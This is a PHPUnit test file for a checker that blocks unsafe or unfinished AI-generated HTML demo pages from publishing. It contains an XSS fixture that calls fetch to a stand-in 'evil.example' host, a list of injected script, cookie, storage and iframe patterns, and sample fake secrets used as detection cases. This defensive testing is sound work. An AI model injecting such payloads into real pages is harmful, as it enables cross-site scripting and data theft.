<?php

namespace Tests\Feature\Demo;

use Modules\Demo\Content\ContentTidy;
use Modules\Demo\Data\DemoSpec;
use Modules\Demo\Data\Finding;
use Modules\Demo\Design\Design;
use Modules\Demo\Design\SolutionKind;
use Modules\Demo\Design\Style;
use Modules\Demo\Design\Trade;
use Modules\Demo\Rendering\DemoRenderer;
use Modules\Demo\Services\DemoChecker;
use Modules\Shared\Support\Colour;
use PHPUnit\Framework\Attributes\DataProvider;
use Tests\TestCase;

class DemoCheckerTest extends TestCase
{
    private const EVIL = '"><script>fetch("https://evil.example")</script><img src=x onerror=alert(1)><!-- \' &amp; </style></title>';

    public function test_a_good_demo_has_no_findings(): void
    {
        $this->assertSame([], $this->findings($this->page()));
        $this->assertLessThan(60_000, strlen($this->page()));
    }

    public function test_every_style_passes_and_no_two_look_the_same(): void
    {
        $pages = array_map(fn (Style $style): string => $this->page(style: $style), Style::cases());

        $this->assertSame([[]], array_values(array_unique(array_map($this->findings(...), $pages), SORT_REGULAR)));
        $this->assertCount(count(Style::cases()), array_unique($pages));

        foreach (Style::cases() as $place => $style) {
            $this->assertStringContainsString("<body class=\"style-{$style->value} menu-", $pages[$place]);
            $this->assertSame(1, substr_count($pages[$place], '<nav id="menu"'));
        }
    }

    public function test_html_from_the_ai_or_the_business_name_stays_text(): void
    {
        $clean = $this->page();
        $answer = DemoContent::answer();
        array_walk_recursive($answer, function (mixed &$value, string|int $key): void {
            if (is_string($value) && ! in_array($key, ['kind', 'type', 'id', 'screen'], true)) {
                $value = self::EVIL;
            }
        });

        $html = $this->page($answer, self::EVIL);

        $this->assertStringNotContainsString('<img', $html);
        $this->assertSame([1, 1], [substr_count($html, '<script'), substr_count($html, '</style>')]);
        $findings = (new DemoChecker)->check($html)->findings;
        $this->assertEqualsCanonicalizing(['wording', 'sample_data', 'content'], array_values(array_unique(array_map(fn (Finding $finding): string => $finding->check, $findings))));
        $this->assertStringContainsString('Asha Dairy', $clean);
    }

    /** @return array<string, array{string, string, string}> */
    public static function damage(): array
    {
        return [
            'second script' => ['</body>', '<script>alert(1)</script></body>', 'structure'],
            'click handler' => ['<main>', '<main onclick="x()">', 'structure'],
            'picture from outside' => ['<main>', '<main><img src="https://a.example/x.png"/>', 'structure'],
            'frame' => ['<main>', '<main><iframe></iframe>', 'structure'],
            'link' => ['<main>', '<main><a href="https://a.example">x</a>', 'structure'],
            'inline style' => ['<main>', '<main style="background:url(//a.example)">', 'structure'],
            'comment' => ['<main>', '<main><!-- hidden -->', 'structure'],
            'not closed' => ['</main>', '', 'structure'],
            'same id twice' => ['<main>', '<main id="menu">', 'structure'],
            'network call' => ["'use strict';", "'use strict'; fetch('x');", 'code'],
            'address in script' => ["'use strict';", "'use strict'; var a = 'https://a.example';", 'code'],
            'storage' => ["'use strict';", "'use strict'; localStorage.x = 1;", 'code'],
            'cookies' => ["'use strict';", "'use strict'; document.cookie;", 'code'],
            'leaves the page' => ["'use strict';", "'use strict'; window.top.x();", 'code'],
            'writes html' => ["'use strict';", "'use strict'; x.innerHTML = 1;", 'code'],
            'changed script' => ["'use strict';", "'use strict'; var harmless = 1;", 'code'],
            'font from outside' => ['*{box-sizing', '@import "x";*{box-sizing', 'code'],
            'no policy' => ['default-src &#039;none&#039;', 'default-src *', 'code'],
            'refresh' => ['<title>', '<meta http-equiv="refresh" content="0"/><title>', 'code'],
            'can be indexed' => ['noindex, nofollow', 'index', 'code'],
            'no viewport' => ['width=device-width, ', '', 'mobile'],
            'no small screens' => ['@media (max-width:800px)', '@media (min-width:1px)', 'mobile'],
            'wide table' => ['class="scroll"', 'class="wide"', 'mobile'],
            'dead menu entry' => ['<button type="button" data-go="S2" ', '<button type="button" data-go="S9" ', 'navigation'],
            'dead button' => ['data-do="step"', 'data-do="nothing"', 'buttons'],
            'button without use' => ['data-status="now"', 'data-x="now"', 'buttons'],
            'field without label' => ['<label for="S3-2-1">', '<label for="S3-2-99">', 'forms'],
            'form without table' => ['data-adds-to="S2-1"', 'data-adds-to="S9-1"', 'forms'],
            'form without button' => ['data-do="send"', 'data-do="choose"', 'forms'],
            'no sample bar' => ['Demo with sample data.', 'Demo.', 'labels'],
            'block without label' => ['<span class="tag" data-label="sample">Sample data</span>', '', 'labels'],
            'no maker' => ['data-made-by="name"', 'data-x="name"', 'branding'],
        ];
    }

    #[DataProvider('damage')]
    public function test_damage_blocks_publishing(string $from, string $to, string $check): void
    {
        $html = $this->page();
        $damaged = str_replace($from, $to, $html);
        $this->assertNotSame($html, $damaged);

        $report = (new DemoChecker)->check($damaged);

        $this->assertFalse($report->isPublishable());
        $this->assertContains($check, array_map(fn (Finding $finding): string => $finding->check, $report->critical()));
    }

    #[DataProvider('texts')]
    public function test_words_that_must_not_be_there(string $text, string $check, bool $isCritical = true): void
    {
        $answer = DemoContent::answer();
        $answer['screens'][0]['blocks'][2]['text'] = $text;

        $report = (new DemoChecker)->check($this->page($answer));

        $this->assertSame($isCritical, ! $report->isPublishable(), $text);
        $this->assertSame([$check, 'S1'], [$report->findings[0]->check, $report->findings[0]->part]);
    }

    /** @return list<array{0: string, 1: string, 2?: bool}> */
    public static function texts(): array
    {
        return [
            ['It has a low Cost.', 'wording'], ['The profit margin is good.', 'wording'], ['See the pricing', 'wording'],
            ['Only ₹1,500 a month', 'wording'], ['Rs. 500', 'wording'], ['about 2 lakh', 'wording'], ['500 rupees', 'wording'],
            ['Uses our API', 'wording'], ['Saved in the database', 'wording'], ['Shows live data', 'wording'],
            ['Go to www.asha.in', 'wording'], ['Visit asha.com today', 'wording'], ['Write to a@b.in', 'wording'],
            ['Call 98123 45678', 'wording'], ['Call +91 9812345678', 'wording'], ['Lorem ipsum dolor', 'content'],
            ['Hello {{ name }}', 'content'], ['TODO', 'content'], ['[insert name]', 'content'],
            ['Key sk-ant-api03-abcdefghijkl', 'secrets'], ['password: hunter22', 'secrets'], ['Server 10.0.0.12', 'secrets'],
            ['On localhost', 'secrets'], ['In /var/www/app', 'secrets'],
            ['Due on 2026-12-26', 'content', false],
        ];
    }

    public function test_harmless_words_and_the_name_of_the_business_pass(): void
    {
        $answer = DemoContent::answer();
        $answer['welcome'] = 'Low Cost Rs 99 Shop plans costumes, 1,200 homes and paid orders. Order 10234 is due at 06:30 AM.';

        $this->assertSame([], (new DemoChecker)->check($this->page($answer, 'Low Cost Rs 99 Shop'), DemoContent::spec(), 'Low Cost Rs 99 Shop')->findings);
    }

    public function test_a_file_that_is_too_large_is_refused(): void
    {
        config(['demo.max_bytes' => 1000]);

        $this->assertSame('size', (new DemoChecker)->check($this->page())->critical()[0]->check);
    }

    public function test_only_given_parts_are_compared_with_the_design(): void
    {
        $spec = DemoContent::spec();
        $wider = new DemoSpec(7, 1, 'x', 'x', [...$spec->screens, ['name' => 'Reports', 'purpose' => '', 'elements' => []]], $spec->workflows, [...$spec->simulated, 'Maps']);

        $findings = (new DemoChecker)->check($this->page(), $wider)->critical();

        $this->assertSame(['S4', 'F3'], array_map(fn (Finding $finding): ?string => $finding->part, $findings));
    }

    /** @param  array<string, mixed>|null  $answer */
    private function page(?array $answer = null, string $name = 'Asha Dairy', Style $style = Style::Care): string
    {
        $content = $this->app->make(ContentTidy::class)->tidy($answer ?? DemoContent::answer(), DemoContent::spec());

        $design = new Design($style, Colour::parse('#0f766e'), Colour::parse('#f2a65a'), false, Trade::Food, SolutionKind::Office);

        return $this->app->make(DemoRenderer::class)->render($name, $content, $design);
    }

    /** @return list<array<string, mixed>> */
    private function findings(string $html): array
    {
        return array_map(fn (Finding $finding): array => $finding->toArray(), (new DemoChecker)->check($html, DemoContent::spec(), 'Asha Dairy')->findings);
    }
}
